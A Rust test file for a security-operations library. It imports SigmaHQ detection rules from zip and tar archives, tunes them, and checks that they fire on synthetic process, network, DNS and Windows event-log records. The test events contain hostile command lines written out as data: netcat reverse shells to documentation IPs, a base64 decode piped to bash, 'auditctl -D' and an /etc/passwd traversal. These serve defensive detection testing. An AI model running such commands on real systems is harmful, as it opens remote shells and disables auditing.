//! Library tests over real SigmaHQ rules (tests/fixtures/sigmahq, DRL 1.1, see its NOTICE).

use crate::archive::tests::{tar_gz, zip};
use crate::compile::{Exclusion, ExclusionOp, Tuning};
use crate::library::{Count, Library, ListQuery, SigmaError};
use crate::mapping::FieldMapping;
use rusqlite::Connection;
use secops_core::{Event, Severity};
use std::path::{Path, PathBuf};
use time::OffsetDateTime;

const NETCAT: &str = "7f734ed0-4f47-46c0-837f-6ee62505abd9";
const BASE64: &str = "ba592c6d-6888-43c3-b8c6-689b8fe47337";
const CALLBACK: &str = "dbfc7c98-04ab-4ab7-aa94-c74d22aa7376";
const AUDITCTL: &str = "bed26dea-4525-47f4-b24a-76e30e44ffb0";
const INTERACTIVE: &str = "ea3ecad2-db86-4a89-ad0b-132a10d2db55";
const FIELDREF: &str = "f01d1f70-cd41-42ec-9c0b-26dd9c22bf29";
const COBALT_DNS: &str = "2975af79-28c4-4d2f-a951-9095f229df29";

fn fixtures() -> Vec<(String, Vec<u8>)> {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/sigmahq");
    fn walk(dir: &Path, out: &mut Vec<PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                walk(&p, out);
            } else {
                out.push(p);
            }
        }
    }
    let mut files = Vec::new();
    walk(&root, &mut files);
    files.sort();
    files
        .into_iter()
        .map(|p| {
            let rel = p
                .strip_prefix(&root)
                .unwrap()
                .to_string_lossy()
                .into_owned();
            (rel, std::fs::read(&p).unwrap())
        })
        .collect()
}

fn release_zip() -> Vec<u8> {
    let f = fixtures();
    let refs: Vec<(&str, &[u8])> = f.iter().map(|(p, b)| (p.as_str(), b.as_slice())).collect();
    zip(&refs, true)
}

fn now() -> OffsetDateTime {
    OffsetDateTime::from_unix_timestamp(1_800_000_000).unwrap()
}

fn lib() -> Library {
    Library::open(
        Connection::open_in_memory().unwrap(),
        FieldMapping::builtin(),
    )
    .unwrap()
}

fn proc(exe: &str, cmd: &str) -> Event {
    let mut e = Event::new("agent", "web1", "process started");
    e.kind = "edr.process".into();
    e.action = Some("process_start".into());
    e.time = now();
    e.fields.insert("process.executable".into(), exe.into());
    e.fields.insert("process.command_line".into(), cmd.into());
    e
}

#[test]
fn a_release_archive_imports_with_a_full_report() {
    let l = lib();
    let r = l
        .import(&release_zip(), "sigma_all_rules.zip", "ana", now())
        .unwrap();
    assert_eq!((r.files, r.rules, r.added, r.updated), (23, 23, 23, 0));
    assert_eq!(r.compiled, 22, "{:?}", r.unsupported);
    assert_eq!(r.unsupported.len(), 1);
    assert_eq!(r.unsupported[0].id, FIELDREF);
    assert!(r.unsupported[0].problems[0].contains("fieldref"));
    assert_eq!(r.mapped, 20);
    assert_eq!(r.enabled_by_default, 19, "experimental auditctl stays off");
    assert_eq!(r.enabled, 19);
    // The Windows logsources map (Sysmon categories, Security, System,
    // Defender, PowerShell); only the JVM application rule is left.
    assert_eq!(
        r.unmapped_logsources,
        [Count {
            name: "jvm/application".into(),
            count: 1
        }]
    );
    assert!(
        r.unmapped_fields
            .iter()
            .any(|c| c.name == "linux/process_creation ParentCommandLine")
    );
    // The report is kept.
    assert_eq!(l.imports(5).unwrap()[0], r);

    let d = l.get(NETCAT).unwrap();
    assert!(d.summary.enabled && d.summary.default_enabled);
    assert_eq!(d.license, "DRL-1.1");
    assert!(d.attribution.contains("Nasreddine Bencherchali"));
    assert!(
        d.yaml
            .starts_with("title: Potential Netcat Reverse Shell Execution")
    );
    assert!(d.compiled.as_ref().unwrap().contains("__logsource"));
    assert_eq!(d.kinds, ["edr.process"]);
    assert_eq!(
        d.path,
        "rules/linux/process_creation/proc_creation_lnx_netcat_reverse_shell.yml"
    );
    let i = l.get(INTERACTIVE).unwrap();
    assert!(!i.summary.enabled);
    assert_eq!(i.unmapped, ["field ParentCommandLine"]);
    assert!(!l.get(AUDITCTL).unwrap().summary.enabled);
}

#[test]
fn imported_rules_fire_on_their_events_only() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let a = l.evaluate(&proc("/usr/bin/nc", "nc -e /bin/sh 203.0.113.9 4444"));
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].rule_id, format!("sigma-{NETCAT}"));
    assert_eq!(a[0].severity, Severity::High);
    assert_eq!(a[0].techniques[0].id, "T1059");
    assert_eq!(
        l.evaluate(&proc("/usr/bin/base64", "base64 -d /tmp/x | bash "))
            .len(),
        1
    );
    assert!(l.evaluate(&proc("/usr/bin/nc", "nc -l 4444")).is_empty());

    let mut net = Event::new("agent", "web1", "connection");
    net.kind = "edr.network".into();
    net.action = Some("connection_open".into());
    net.dst_ip = Some("203.0.113.9".into());
    net.fields
        .insert("network.direction".into(), "outbound".into());
    net.fields.insert("destination.port".into(), "4444".into());
    assert_eq!(l.evaluate(&net)[0].rule_id, format!("sigma-{CALLBACK}"));
    net.dst_ip = Some("10.1.2.3".into());
    assert!(
        l.evaluate(&net).is_empty(),
        "the cidr filter keeps local ranges out"
    );

    let mut dns = Event::new("sensor", "s1", "dns");
    dns.kind = "ndr.dns".into();
    dns.fields
        .insert("dns.question.name".into(), "aaa.stage.123.example".into());
    assert_eq!(l.evaluate(&dns)[0].rule_id, format!("sigma-{COBALT_DNS}"));

    let mut ssh = Event::new("syslog", "web1", "fatal: Corrupted MAC on input. [preauth]");
    ssh.kind = "sshd".into();
    assert_eq!(l.evaluate(&ssh).len(), 1);
    // The same text on another kind is not an sshd log.
    ssh.kind = "sudo".into();
    assert!(l.evaluate(&ssh).is_empty());

    let ids = l.technique_ids();
    assert!(ids.contains(&"T1059".to_owned()) && ids.contains(&"T1571".to_owned()));
}

#[test]
fn reimport_updates_by_id_and_keeps_the_admins_choices() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let t = Tuning {
        enabled: Some(false),
        severity: Some(Severity::Critical),
        exclusions: vec![Exclusion {
            field: "host".into(),
            op: ExclusionOp::Equals,
            value: "lab1".into(),
        }],
    };
    l.set_tuning(NETCAT, t.clone(), "ana", now()).unwrap();
    l.set_tuning(
        AUDITCTL,
        Tuning {
            enabled: Some(true),
            ..Tuning::default()
        },
        "ana",
        now(),
    )
    .unwrap();
    assert!(l.get(AUDITCTL).unwrap().summary.enabled);

    // A newer release: the base64 rule changed level, one rule left the archive.
    let mut f = fixtures();
    for (p, b) in &mut f {
        if p.ends_with("proc_creation_lnx_base64_execution.yml") {
            *b = String::from_utf8(b.clone())
                .unwrap()
                .replace("level: medium", "level: high")
                .into_bytes();
        }
    }
    f.retain(|(p, _)| !p.ends_with("java_local_file_read.yml"));
    let refs: Vec<(&str, &[u8])> = f.iter().map(|(p, b)| (p.as_str(), b.as_slice())).collect();
    let r = l
        .import(&tar_gz(&refs), "sigma.tar.gz", "inbox", now())
        .unwrap();
    assert_eq!((r.added, r.updated, r.unchanged), (0, 1, 21));
    assert_eq!(l.get(BASE64).unwrap().summary.level, "high");
    let n = l.get(NETCAT).unwrap();
    assert_eq!(n.tuning, t);
    assert!(!n.summary.enabled);
    assert_eq!(n.summary.severity, Severity::Critical);
    assert!(
        l.get(AUDITCTL).unwrap().summary.enabled,
        "kept on by the admin"
    );
    assert!(
        l.get("e032f5bc-4563-4096-ae3b-064bab588685").is_some(),
        "rules not in the archive stay"
    );
    assert!(
        l.evaluate(&proc("/usr/bin/nc", "nc -e /bin/sh x"))
            .is_empty()
    );
}

#[test]
fn tuning_rules_out_bad_choices_and_bulk_toggles_work() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let e = l
        .set_tuning(
            FIELDREF,
            Tuning {
                enabled: Some(true),
                ..Tuning::default()
            },
            "ana",
            now(),
        )
        .unwrap_err();
    assert!(matches!(e, SigmaError::Invalid(m) if m.contains("fieldref")));
    assert!(matches!(
        l.set_tuning("nope", Tuning::default(), "ana", now()),
        Err(SigmaError::NotFound(_))
    ));
    // Exclusions apply at once.
    l.set_tuning(
        NETCAT,
        Tuning {
            exclusions: vec![Exclusion {
                field: "process.command_line".into(),
                op: ExclusionOp::Contains,
                value: "pentest".into(),
            }],
            ..Tuning::default()
        },
        "ana",
        now(),
    )
    .unwrap();
    assert!(
        l.evaluate(&proc("/usr/bin/nc", "nc -e /bin/sh pentest-box"))
            .is_empty()
    );
    assert_eq!(l.evaluate(&proc("/usr/bin/nc", "nc -e /bin/sh x")).len(), 1);

    let linux = ListQuery {
        logsource: "linux/process_creation".into(),
        ..ListQuery::default()
    };
    let ids = l.matching_ids(&linux);
    assert_eq!(ids.len(), 4);
    let changed = l.set_enabled_many(&ids, Some(true), "ana", now()).unwrap();
    assert_eq!(
        changed, 4,
        "unmapped rules can be enabled by hand; they still compile"
    );
    assert_eq!(l.stats().enabled, 21);
    l.set_enabled_many(&ids, None, "ana", now()).unwrap();
    assert_eq!(l.stats().enabled, 19);
    let all = l.matching_ids(&ListQuery::default());
    assert_eq!(
        l.set_enabled_many(&all, Some(true), "ana", now()).unwrap(),
        22,
        "the one that does not compile is skipped"
    );
    assert_eq!(l.stats().enabled, 22);
}

#[test]
fn list_filters_and_facets() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let all = l.list(&ListQuery::default());
    assert_eq!(all.total, 23);
    assert_eq!(all.facets["state"]["unsupported"], 1);
    assert_eq!(all.facets["level"]["critical"], 3);
    assert_eq!(all.facets["tactic"]["execution"], 6);
    assert_eq!(all.facets["logsource"]["windows/system"], 2);
    let q = |f: fn(&mut ListQuery)| {
        let mut q = ListQuery::default();
        f(&mut q);
        l.list(&q).total
    };
    assert_eq!(q(|q| q.status = "experimental".into()), 1);
    assert_eq!(q(|q| q.level = "high".into()), 9);
    assert_eq!(q(|q| q.enabled = "true".into()), 19);
    assert_eq!(q(|q| q.state = "unmapped".into()), 2);
    assert_eq!(q(|q| q.tactic = "command-and-control".into()), 2);
    assert_eq!(q(|q| q.q = "netcat".into()), 1);
    assert_eq!(q(|q| q.q = "t1059".into()), 6);
    let page = l.list(&ListQuery {
        offset: 2,
        limit: Some(3),
        ..ListQuery::default()
    });
    assert_eq!(page.rules.len(), 3);
    assert_eq!(page.rules[0].title, all.rules[2].title);
}

#[test]
fn a_hit_test_counts_per_day_without_raising() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let mut events = Vec::new();
    for day in 0..3 {
        for i in 0..=day {
            let mut e = proc("/usr/bin/nc", "nc -e /bin/bash 198.51.100.4 9001");
            e.time = now() + time::Duration::days(day) + time::Duration::minutes(i);
            events.push(e);
        }
        events.push(proc("/usr/bin/ls", "ls"));
    }
    let r = l.test(NETCAT, None, &events).unwrap();
    assert_eq!((r.hits, r.scanned), (6, 9));
    assert_eq!(
        r.by_day.iter().map(|d| d.hits).collect::<Vec<_>>(),
        [1, 2, 3]
    );
    assert_eq!(r.sample.len(), 6);
    // A proposed exclusion is tried before it is saved.
    let t = Tuning {
        exclusions: vec![Exclusion {
            field: "process.command_line".into(),
            op: ExclusionOp::Contains,
            value: "198.51.100.4".into(),
        }],
        ..Tuning::default()
    };
    assert_eq!(l.test(NETCAT, Some(t), &events).unwrap().hits, 0);
    assert_eq!(l.get(NETCAT).unwrap().tuning, Tuning::default());
    // Disabled rules can be tested before they are turned on.
    assert_eq!(
        l.test(AUDITCTL, None, &[proc("/usr/sbin/auditctl", "auditctl -D")])
            .unwrap()
            .hits,
        1
    );
    assert!(l.test(FIELDREF, None, &events).is_err());
}

#[test]
fn the_inbox_imports_new_files_once_and_survives_a_restart() {
    let dir = tempfile::tempdir().unwrap();
    let db = dir.path().join("soc.db");
    let inbox = dir.path().join("inbox");
    std::fs::create_dir(&inbox).unwrap();
    let file = inbox.join("sigma_all_rules.zip");
    std::fs::write(&file, release_zip()).unwrap();
    std::fs::write(inbox.join("notes.txt"), "ignored").unwrap();
    let old = std::time::SystemTime::now() - std::time::Duration::from_secs(60);
    std::fs::File::options()
        .write(true)
        .open(&file)
        .unwrap()
        .set_modified(old)
        .unwrap();
    let real_now = OffsetDateTime::now_utc();
    {
        let l = Library::open(Connection::open(&db).unwrap(), FieldMapping::builtin()).unwrap();
        let r = l.scan_inbox(&inbox, real_now);
        assert_eq!(r.len(), 1);
        assert_eq!(r[0].added, 23);
        assert_eq!(r[0].author, "inbox");
        assert!(l.scan_inbox(&inbox, real_now).is_empty(), "imported once");
        l.set_tuning(
            NETCAT,
            Tuning {
                enabled: Some(false),
                ..Tuning::default()
            },
            "ana",
            real_now,
        )
        .unwrap();
        assert!(
            l.scan_inbox(&dir.path().join("missing"), real_now)
                .is_empty()
        );
    }
    let l = Library::open(Connection::open(&db).unwrap(), FieldMapping::builtin()).unwrap();
    assert_eq!(l.stats().total, 23);
    assert_eq!(l.stats().enabled, 18);
    assert!(!l.get(NETCAT).unwrap().summary.enabled);
}

#[test]
fn an_extended_mapping_turns_rules_on() {
    let ext = "logsources:\n  - name: jvm\n    product: jvm\n    category: application\n    kinds: [java]\n";
    let l = Library::open(
        Connection::open_in_memory().unwrap(),
        FieldMapping::with_extension(ext).unwrap(),
    )
    .unwrap();
    let r = l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    assert_eq!(r.enabled_by_default, 20);
    let mut e = Event::new(
        "syslog",
        "app1",
        "java.io.FileNotFoundException: /../../../etc/passwd",
    );
    e.kind = "java".into();
    assert_eq!(l.evaluate(&e).len(), 1);
}

#[test]
fn a_bad_upload_is_refused_plainly() {
    let l = lib();
    assert!(matches!(
        l.import(b"not an archive", "x.bin", "ana", now()),
        Err(SigmaError::Archive(_))
    ));
    assert!(matches!(
        l.import(
            &zip(&[("README.md", b"# none")], false),
            "x.zip",
            "ana",
            now()
        ),
        Err(SigmaError::Invalid(_))
    ));
    let r = l
        .import(b"title: broken\nid: x\n", "one.yml", "ana", now())
        .unwrap();
    assert_eq!((r.rules, r.failed.len()), (0, 1));
}

/// A Windows event log fixture (crates/secops-winlog), normalized as the server does.
fn winlog(name: &str, edit: impl Fn(String) -> String) -> Event {
    let path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../secops-winlog/tests/fixtures/xml")
        .join(name);
    let xml = edit(std::fs::read_to_string(path).unwrap());
    let mut e = secops_winlog::parse_xml(&xml).unwrap().to_raw_event();
    assert!(secops_winlog::normalize(&mut e), "{name}");
    e
}

fn fired(l: &Library, e: &Event) -> Vec<String> {
    let mut ids: Vec<String> = l
        .evaluate(e)
        .into_iter()
        .map(|a| a.rule_id.trim_start_matches("sigma-").to_owned())
        .collect();
    ids.sort();
    ids
}

#[test]
fn windows_rules_fire_on_normalized_event_log_records() {
    let l = lib();
    l.import(&release_zip(), "r.zip", "ana", now()).unwrap();
    let same = |x: String| x;
    let cases: [(&str, Event); 9] = [
        // Sysmon 1: Image|endswith plus the CommandLine selections.
        (
            "ca2092a1-c273-4878-9b4b-0d60115bf5ea",
            winlog("sysmon-1.xml", same),
        ),
        // Security 1102 with Provider_Name Microsoft-Windows-Eventlog.
        (
            "d99b79d2-0a6f-4f46-ad8b-260b6e17f982",
            winlog("security-1102.xml", same),
        ),
        // System 104: Channel is the cleared log, from UserData.
        (
            "a62b37e0-45d3-48d9-a517-90c1a1b0186b",
            winlog("system-104.xml", |x| {
                x.replace(
                    "      <Channel>System</Channel>",
                    "      <Channel>Microsoft-Windows-TaskScheduler/Operational</Channel>",
                )
            }),
        ),
        // System 7045 with a Temp ImagePath.
        (
            "1d61f71d-59d2-479e-9562-4ff5f4ead16b",
            winlog("system-7045.xml", |x| {
                x.replace("C:\\Users\\Public\\", "C:\\Temp\\")
            }),
        ),
        (
            "57b649ef-ff42-4fb0-8bf6-62da243a1708",
            winlog("defender-1116.xml", same),
        ),
        (
            "20f0ee37-5942-4e45-b7d5-c5b5db9df5cd",
            winlog("sysmon-13.xml", same),
        ),
        (
            "d5601f8c-b26f-4ab0-9035-69e11a8d4ad2",
            winlog("sysmon-17.xml", same),
        ),
        (
            "403c2cc0-7f6b-4925-9423-bfa573bed7eb",
            winlog("powershell-4104.xml", |x| {
                x.replace("Net.WebClient", "System.Net.WebClient")
            }),
        ),
        (
            "613c03ba-0779-4a53-8a1f-47f914a4ded3",
            winlog("sysmon-22.xml", |x| {
                x.replace("c2.badcdn.example", "userstorage.mega.co.nz")
            }),
        ),
    ];
    for (id, e) in &cases {
        assert_eq!(fired(&l, e), [*id], "{}: {:?}", e.kind, e.fields);
    }
    // The same records untouched, where the edit was what made them match.
    assert!(
        fired(&l, &winlog("system-104.xml", same)).is_empty(),
        "System is covered elsewhere"
    );
    assert!(fired(&l, &winlog("system-7045.xml", same)).is_empty());
    assert!(fired(&l, &winlog("sysmon-22.xml", same)).is_empty());
    // A Linux process start meets no Windows rule, and a Windows one no Linux rule.
    assert!(fired(&l, &proc("/usr/bin/powershell.exe", "x -e SQBFAFgA")).is_empty());
    assert!(fired(&l, &winlog("sysmon-3.xml", same)).is_empty());
}
